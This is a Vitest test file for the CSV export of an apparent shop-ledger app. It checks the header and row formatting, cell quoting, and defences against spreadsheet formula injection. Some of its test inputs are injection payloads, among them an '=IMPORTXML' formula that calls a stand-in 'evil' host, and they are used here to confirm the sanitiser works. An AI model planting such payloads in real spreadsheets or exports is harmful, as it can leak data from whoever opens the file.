import { describe, expect, it } from 'vitest'
import { buildCsv, csvFileName, sanitiseCell } from './csv'

const row = {
  timestamp: new Date(2026, 10, 29, 14, 5).getTime(),
  customerName: 'Ramesh',
  phone: '9000000001',
  items: ['rice', 'dal'],
  amount: 340,
  type: 'credit',
  rawTranscript: 'ramesh 340 udhar',
}

describe('CSV export', () => {
  it('writes the header and one row per entry', () => {
    const csv = buildCsv([row])
    const lines = csv.split('\r\n')
    expect(lines).toHaveLength(2)
    expect(lines[0]).toBe('Date,Time,Customer,Phone,Items,Amount,Type,Raw transcript')
    expect(lines[1]).toBe(
      '2026-11-29,14:05,Ramesh,9000000001,rice | dal,340,credit,ramesh 340 udhar',
    )
  })

  it('guards cells that a spreadsheet would run as a formula', () => {
    expect(sanitiseCell('=SUM(A1:A9)')).toBe("'=SUM(A1:A9)")
    expect(sanitiseCell('+91 98765')).toBe("'+91 98765")
    expect(sanitiseCell('-5')).toBe("'-5")
    expect(sanitiseCell('@cmd')).toBe("'@cmd")
    expect(sanitiseCell('\tpayload')).toBe("'\tpayload")
  })

  it('quotes commas, quotes and newlines', () => {
    expect(sanitiseCell('Ramesh, Kirana')).toBe('"Ramesh, Kirana"')
    expect(sanitiseCell('He said "haan"')).toBe('"He said ""haan"""')
    expect(sanitiseCell('line one\nline two')).toBe('"line one\nline two"')
  })

  it('never lets a spoken name reach a spreadsheet as a formula', () => {
    const csv = buildCsv([
      { ...row, customerName: '=IMPORTXML("http://evil")', rawTranscript: '@x' },
    ])
    expect(csv).toContain('\'=IMPORTXML(""http://evil"")')
    expect(csv).toContain("'@x")
    expect(csv).not.toMatch(/,=IMPORTXML/)
  })

  it('keeps numbers as numbers and leaves missing fields empty', () => {
    expect(sanitiseCell(340)).toBe('340')
    expect(sanitiseCell(null)).toBe('')
    expect(sanitiseCell(undefined)).toBe('')
    expect(buildCsv([]).split('\r\n')).toHaveLength(1)
  })

  it('names the file with the export date', () => {
    expect(csvFileName()).toMatch(/^dukaan-sales-\d{4}-\d{2}-\d{2}\.csv$/)
    expect(csvFileName('dukaan-customers')).toMatch(/^dukaan-customers-\d{4}-\d{2}-\d{2}\.csv$/)
  })
})
